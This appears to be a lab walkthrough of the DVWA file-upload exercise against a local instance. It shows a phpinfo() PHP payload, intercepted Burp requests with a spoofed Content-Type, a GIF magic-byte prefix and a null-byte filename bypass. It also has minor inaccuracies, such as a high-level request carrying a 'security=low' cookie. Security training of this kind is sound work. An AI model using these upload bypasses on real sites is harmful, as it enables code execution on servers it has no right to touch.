# DVWA - File Upload

Uploaded files represent a significant risk to web applications. The first step in many attacks is to get some code to the system to be attacked. Then the attacker only needs to find a way to get the code executed. Using a file upload helps the attacker accomplish the first step. The consequences of unrestricted file upload can vary, including complete system takeover, an overloaded file system, forwarding attacks to backend systems, and simple defacement. It depends on what the application does with the uploaded file, including where it is stored.

Objective: Execute a PHP function on the target system (such as [`phpinfo()`](https://secure.php.net/manual/en/function.phpinfo.php) or [`system()`](https://secure.php.net/manual/en/function.system.php)) using the file upload vulnerability.

## Security Level: Low

We are presented with a file upload form.

![alt text](pics/fu_LowSec1.png)

The intention is to upload images. But it may accept different file types. We upload a very simple `php` file named `info.php`:

```
<?php
  phpinfo();
?>
```

The web app displays `../../hackable/uploads/info.php succesfully uploaded!`. Navigating to `http://localhost:4280/hackable/uploads/info.php` executes `phpinfo()`:

![alt text](pics/fu_lowSec2.png)

> In the real world, Direct Access is not this easy. It would likely require automated directory brute-forcing tools to find the file in order to execute.

## Security Level: Medium

Trying to upload the `php` file again results in the message `Your image was not uploaded. We can only accept JPEG or PNG images.`

Uploading the file and intercepting the form submit with Burp shows a `Content-Type` header.

```
POST /vulnerabilities/upload/ HTTP/1.1
Host: localhost:4280
Content-Length: 428
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarySrDudQUB986hoYZ1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/upload/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=c8b76f7db4de1cb1fc349c7243d9f53d; security=medium
Connection: keep-alive

------WebKitFormBoundarySrDudQUB986hoYZ1
Content-Disposition: form-data; name="MAX_FILE_SIZE"

100000
------WebKitFormBoundarySrDudQUB986hoYZ1
Content-Disposition: form-data; name="uploaded"; filename="info.php"
Content-Type: application/octet-stream

<?php
  phpinfo();
?>
------WebKitFormBoundarySrDudQUB986hoYZ1
Content-Disposition: form-data; name="Upload"

Upload
------WebKitFormBoundarySrDudQUB986hoYZ1--
```

It seems that the file input is checked on the client. That means we can bypass it by tricking the server into thinking an accepted file type was uploaded.

Changing the header to `Content-Type: image/jpeg` and fowarding the request results in success. We get the `../../hackable/uploads/info.php succesfully uploaded!` message.

## Security Level: High

The previous method fails. Exploratory testing - renaming `info.php` to `info.php.png` - shows that the server is also checking file contents in addition to checking the file type (as the upload fails). 

One way to bypass the file content check is to spoof the file signature. We add the GIF magic bytes to the top of the payload:

```
GIF89a
<?php phpinfo(); ?>
```

Testing the upload, we see it is successful:

[text](File_Upload.md)

The next step is to actually get the file to run. Since our file `info.php.png` is not a `php` file type, it won't execute. To get it to execute as a PHP file, we need to add a null byte before `.png` so that when the file is saved, the program will stop reading after hitting `[NULL]`. We intercept the traffic with burp suite, and then append an `A` between the file types:

```
POST /vulnerabilities/upload/ HTTP/1.1
Host: localhost:4280
Content-Length: 422
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryn4ddQjl2fdAYketB
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/upload/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=913f24a4699bc8fb2d56796224a5b1ad; security=low
Connection: keep-alive

------WebKitFormBoundaryn4ddQjl2fdAYketB
Content-Disposition: form-data; name="MAX_FILE_SIZE"

100000
------WebKitFormBoundaryn4ddQjl2fdAYketB
Content-Disposition: form-data; name="uploaded"; filename="info2.phpA.png"
Content-Type: image/png

GIF89a
<?php phpinfo(); ?>
------WebKitFormBoundaryn4ddQjl2fdAYketB
Content-Disposition: form-data; name="Upload"

Upload
------WebKitFormBoundaryn4ddQjl2fdAYketB--
```

The purpose of the `A` is to make it easy to find the correct location to edit in the HEX view. The hex code for a capital `A` is 41. We will replace the `A` in hex with `00`, the null byte.

![alt text](pics/fu_highSec2.png)

Forwarding this request results in the file being uploaded successfully, and navigating to the correct path shows the `phpinfo()` page.


## Security Level: Impossible

This will check everything from all the levels so far, as well then to re-encode the image. This will make a new image, therefore stripping any "non-image" code (including metadata).